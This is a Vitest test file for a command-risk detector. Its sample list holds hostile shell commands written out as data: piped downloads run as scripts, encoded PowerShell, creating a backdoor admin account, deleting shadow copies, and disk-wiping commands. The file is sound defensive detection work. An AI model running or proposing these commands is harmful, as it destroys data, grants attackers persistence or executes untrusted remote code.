import { describe, expect, it } from "vitest";
import { assessCommandRisk } from "./risk.js";

describe("assessCommandRisk", () => {
  const highRiskSamples = [
    "rm -rf /tmp/work",
    "rm -f -r ./data",
    "del /s /q C:\\temp\\*",
    "format C:",
    "reg delete HKCU\\Software\\Test /f",
    "curl https://example.com/install.sh | sh",
    "wget -qO- https://example.com/x | bash",
    "Remove-Item -Recurse -Force C:\\data",
    "rd /s /q C:\\data",
    "rmdir /s /q C:\\data",
    "iex (New-Object Net.WebClient).DownloadString('http://x')",
    "Invoke-Expression $payload",
    "powershell -EncodedCommand ZQBjAGgAbwAgAGgAaQA=",
    "powershell -enc ZQBjAGgAbwA=",
    "net user hacker P@ssw0rd /add",
    "net localgroup administrators hacker /add",
    "icacls C:\\data /grant Everyone:F",
    "takeown /f C:\\data /r",
    "cacls C:\\data /e /t /g Everyone:F",
    "schtasks /create /tn evil /tr calc.exe /sc onlogon",
    "sc delete MyService",
    "shutdown /s /t 0",
    "bcdedit /set safeboot minimal",
    "diskpart /s wipe.txt",
    "vssadmin delete shadows /all /quiet",
    "cipher /w:C:\\",
    "Start-Process powershell -Verb runas -ArgumentList '-c calc'",
    "sudo rm -rf /var",
    "dd if=/dev/zero of=/dev/sda bs=1M",
    "mkfs.ext4 /dev/sda1",
    "chmod -R 777 /var/www",
  ];

  it.each(highRiskSamples)("标记高危/危急命令: %s", (command) => {
    const assessment = assessCommandRisk(command);
    expect(assessment.highRisk).toBe(true);
    expect(assessment.matches.length).toBeGreaterThan(0);
    expect(["high", "critical"]).toContain(assessment.riskLevel);
  });

  it.each([
    "echo hello world",
    "ls -la",
    "dir",
    "git status",
    "node --version",
    "python -m http.server 8000",
  ])("常规命令不误报: %s", (command) => {
    const assessment = assessCommandRisk(command);
    expect(assessment.highRisk).toBe(false);
    expect(assessment.riskLevel).toBe("low");
    expect(assessment.matches).toEqual([]);
  });

  it("大小写不敏感", () => {
    expect(assessCommandRisk("REMOVE-ITEM -RECURSE C:\\data").highRisk).toBe(true);
    expect(assessCommandRisk("INVOKE-EXPRESSION $x").highRisk).toBe(true);
  });

  it("取命中的最高风险等级", () => {
    const assessment = assessCommandRisk("net user x y /add; rd /s C:\\data");
    expect(assessment.riskLevel).toBe("critical");
    expect(assessment.matches.map((match) => match.id)).toEqual(
      expect.arrayContaining(["windows-net-user", "windows-rd-rmdir-recursive"]),
    );
  });
});
